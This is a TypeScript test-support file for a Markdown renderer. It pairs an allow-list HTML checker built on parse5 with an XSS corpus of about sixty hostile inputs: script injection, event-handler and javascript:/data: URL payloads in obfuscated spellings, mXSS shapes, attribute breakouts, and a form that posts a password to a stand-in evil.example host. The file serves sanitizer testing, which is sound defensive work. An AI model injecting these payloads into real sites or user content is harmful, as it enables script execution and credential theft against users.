// Test support for the adversarial rendering tests (FORK-06): a structural allow-list walker over parse5's tree and the
// XSS corpus. Not app code: nothing under src/ imports it, so Vite never bundles it. It judges HTML the way a browser
// parses it, so mXSS-shaped output is caught where a regex scan would miss it.
import { parseFragment } from 'parse5';
import type { DefaultTreeAdapterMap } from 'parse5';
import { SAFE_URL } from './links.ts';

type Node = DefaultTreeAdapterMap['node'];

/** `true` allows any value, a pattern allows the values it matches whole. */
type AttributeRule = true | RegExp;

/** The elements a rendering may hold, each with the attributes it may carry. */
export type AllowList = Readonly<Record<string, Readonly<Record<string, AttributeRule>>>>;

/** Attributes no allow-list can grant: they run code, restyle the page or point a form at a script. */
const NEVER = /^(on.+|style|srcdoc|formaction|action|ping|background|dynsrc|lowsrc)$/i;

const HEADINGS = ['h1', 'h2', 'h3', 'h4', 'h5', 'h6'] as const;

/** What mdToHtml may emit (the copy button of a code block included, with the attributes `copyButton` writes). */
export const MARKDOWN_ALLOW: AllowList = {
  p: {}, br: {}, strong: {}, em: {}, del: {}, pre: {}, hr: {}, blockquote: {}, ul: {}, li: {},
  ...Object.fromEntries(HEADINGS.map((h) => [h, {}])),
  code: { class: /^language-[\w+-]+$/ },
  div: { class: /^cp-code$/ },
  span: { class: /^(cp-mention|cp-at)$/ },
  a: { href: true, target: /^_blank$/, rel: /^noopener noreferrer$/ },
  ol: { start: /^\d+$/ },
  table: {}, thead: {}, tbody: {}, tr: {},
  th: { align: /^(left|right|center)$/ },
  td: { align: /^(left|right|center)$/ },
  input: { checked: true, disabled: true, type: /^checkbox$/ },
  button: { type: /^button$/, class: /^cp-code__copy$/, 'data-copy': true, 'aria-label': true, title: true },
  svg: { class: /^cp-icon$/, viewbox: true, width: true, height: true, fill: true, stroke: true, 'stroke-width': true, 'stroke-linecap': true, 'stroke-linejoin': true, 'aria-hidden': true },
  g: { class: /^cp-code__clipboard$/ },
  rect: { x: true, y: true, width: true, height: true, rx: true },
  path: { class: /^cp-code__done$/, d: /^[\dMlLvVhHcCzZ.,\s-]+$/ },
};

/** What the code highlighter may emit: spans carrying the editor's `tok-*` classes, and the text between them. */
export const HIGHLIGHT_ALLOW: AllowList = { span: { class: /^tok-[\w-]+( tok-[\w-]+)*$/ } };

/**
 * Every way `html` leaves `allow`, one sentence each; empty when it stays inside. Checks elements (template contents
 * included), attributes, the attributes nothing may carry, every `href` against SAFE_URL, and comments (a comment in
 * the output means raw HTML went through).
 */
export function allowListViolations(html: string, allow: AllowList): string[] {
  const violations: string[] = [];
  const visit = (node: Node) => {
    if (node.nodeName === '#comment') { violations.push('a comment node'); return; }
    if ('tagName' in node) {
      const tag = node.tagName.toLowerCase();
      const rules = Object.hasOwn(allow, tag) ? allow[tag] : undefined;
      if (!rules) violations.push(`element <${tag}>`);
      for (const { name, value } of node.attrs) {
        const attribute = name.toLowerCase();
        const rule = rules && Object.hasOwn(rules, attribute) ? rules[attribute] : undefined;
        if (NEVER.test(attribute)) violations.push(`attribute ${attribute} on <${tag}>`);
        else if (rules && (rule === undefined || (rule !== true && !rule.test(value)))) violations.push(`attribute ${attribute}="${value.slice(0, 40)}" on <${tag}>`);
        if (attribute === 'href' && !SAFE_URL.test(value)) violations.push(`unsafe href ${value.slice(0, 40)} on <${tag}>`);
      }
    }
    if ('content' in node) visit(node.content);
    if ('childNodes' in node) for (const child of node.childNodes) visit(child);
  };
  visit(parseFragment(html));
  return violations;
}

/** One hostile input and, when it exercises the mention extension, the session names that make it bite. */
export interface XssCase {
  readonly name: string;
  readonly text: string;
  readonly mentions?: readonly string[];
}

const fire = 'alert(document.domain)';

/** The OWASP-style corpus: raw markup, hostile URLs in every spelling, attribute breakouts, foreign content, mXSS shapes. */
export const XSS_CORPUS: readonly XssCase[] = [
  { name: 'script tag', text: `<script>${fire}</script>` },
  { name: 'script tag, mixed case, with attributes', text: `<ScRiPt src="//evil.example/x.js" async>${fire}</sCrIpT>` },
  { name: 'inline script in a paragraph', text: `hello <script>${fire}</script> world` },
  { name: 'img onerror', text: `<img src=x onerror=${fire}>` },
  { name: 'svg onload', text: `<svg onload=${fire}><circle r=1 /></svg>` },
  { name: 'iframe srcdoc', text: `<iframe srcdoc="<script>${fire}</script>"></iframe>` },
  { name: 'iframe src javascript', text: `<iframe src="javascript:${fire}"></iframe>` },
  { name: 'object data', text: `<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>` },
  { name: 'embed src', text: `<embed src="javascript:${fire}">` },
  { name: 'raw anchor with javascript href', text: `<a href="javascript:${fire}">x</a>` },
  { name: 'javascript link', text: `[x](javascript:${fire})` },
  { name: 'javascript link, mixed case', text: `[x](JaVaScRiPt:${fire})` },
  { name: 'javascript link, numeric entity in the scheme', text: `[x](&#106;avascript:${fire})` },
  { name: 'javascript link, hex entity tab in the scheme', text: `[x](jav&#x09;ascript:${fire})` },
  { name: 'javascript link, literal tab in the scheme', text: `[x](java\tscript:${fire})` },
  { name: 'javascript link, leading whitespace', text: `[x]( javascript:${fire})` },
  { name: 'javascript link, angle-bracketed destination', text: `[x](<javascript:${fire}>)` },
  { name: 'javascript autolink', text: `<javascript:${fire}>` },
  { name: 'data link', text: '[x](data:text/html,<script>alert(1)</script>)' },
  { name: 'data link, base64', text: '[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)' },
  { name: 'vbscript link', text: '[x](vbscript:msgbox(1))' },
  { name: 'file link', text: '[x](file:///etc/passwd)' },
  { name: 'reference-style javascript link', text: `[x][r]\n\n[r]: javascript:${fire}` },
  { name: 'reference-style javascript link, full reference', text: `[x][]\n\n[x]: JAVASCRIPT:${fire} "title"` },
  { name: 'image with javascript source', text: `![x](javascript:${fire})` },
  { name: 'image alt breakout', text: '![x" onerror="alert(1)](http://a.example/b.png)' },
  { name: 'remote image', text: '![tracker](https://evil.example/pixel.gif)' },
  { name: 'link text attribute breakout', text: '[a" onmouseover="alert(1)](http://a.example)' },
  { name: 'link destination attribute breakout', text: '[x](http://a.example/" onmouseover="alert(1))' },
  { name: 'link destination breakout, angle brackets', text: '[x](<http://a.example/"onmouseover="alert(1)>)' },
  { name: 'link title attribute breakout', text: '[x](http://a.example "t\\" onmouseover=\\"alert(1)")' },
  { name: 'code fence info string breakout', text: '```js" onmouseover="alert(1)\ncode\n```' },
  { name: 'code fence info string with markup', text: '```<script>alert(1)</script>\ncode\n```' },
  { name: 'code fence info string with a class breakout', text: '```js onclick=alert(1)\ncode\n```' },
  { name: 'code block closing tags', text: '```\n</code></pre></div><script>alert(1)</script>\n```' },
  { name: 'inline code with markup', text: '`</code><img src=x onerror=alert(1)>`' },
  { name: 'MathML mglyph mXSS', text: '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>' },
  { name: 'MathML annotation-xml', text: '<math><annotation-xml encoding="text/html"><script>alert(1)</script></annotation-xml></math>' },
  { name: 'noscript mXSS', text: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">' },
  { name: 'paragraph close then img', text: '</p><img src=x onerror=alert(1)>' },
  { name: 'select and template mXSS', text: '<select><template><style></select><img src=x onerror=alert(1)>' },
  { name: 'CSS style attribute', text: '<div style="background:url(javascript:alert(1))">x</div>' },
  { name: 'CSS style element', text: '<style>@import "https://evil.example/x.css"; body{display:none}</style>' },
  { name: 'link element stylesheet', text: '<link rel="stylesheet" href="https://evil.example/x.css">' },
  { name: 'base element', text: '<base href="https://evil.example/">' },
  { name: 'meta refresh', text: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">' },
  { name: 'table cell payloads', text: '| a | b |\n|---|---|\n| <img src=x onerror=alert(1)> | [x](javascript:alert(1)) |' },
  { name: 'table alignment breakout', text: '| a |\n|:-" onclick="alert(1):|\n| x |' },
  { name: 'form formaction', text: '<form><button formaction="javascript:alert(1)">x</button></form>' },
  { name: 'form action', text: '<form action="https://evil.example/steal"><input name=pw></form>' },
  { name: 'task list item with markup', text: '- [x] <script>alert(1)</script>\n- [ ] <img src=x onerror=alert(1)>' },
  { name: 'heading with markup', text: '# <script>alert(1)</script>' },
  { name: 'emphasis around markup', text: '*<script>alert(1)</script>* **<img src=x onerror=alert(1)>**' },
  { name: 'html comment hiding markup', text: '<!-- --><script>alert(1)</script><!-- -->' },
  { name: 'conditional comment', text: '<!--[if IE]><script>alert(1)</script><![endif]-->' },
  { name: 'CDATA section', text: '<![CDATA[<script>alert(1)</script>]]>' },
  { name: 'NUL byte inside a tag name', text: '<scr\u0000ipt>alert(1)</scr\u0000ipt>' },
  { name: 'bidi override prefix', text: '‮evil.js‬ [x](javascript:alert(1))' },
  { name: 'hard line break then markup', text: 'a  \n<script>alert(1)</script>' },
  { name: 'mention name with markup', text: '@x"><img src=x onerror=alert(1)> hello', mentions: ['x"><img src=x onerror=alert(1)>'] },
  { name: 'mention name that is a tag', text: '@<script> and @b', mentions: ['<script>', 'b'] },
  { name: 'entity soup', text: '&lt;script&gt;alert(1)&lt;/script&gt; &#x3C;script&#x3E; &amp;lt;script&amp;gt;' },
];
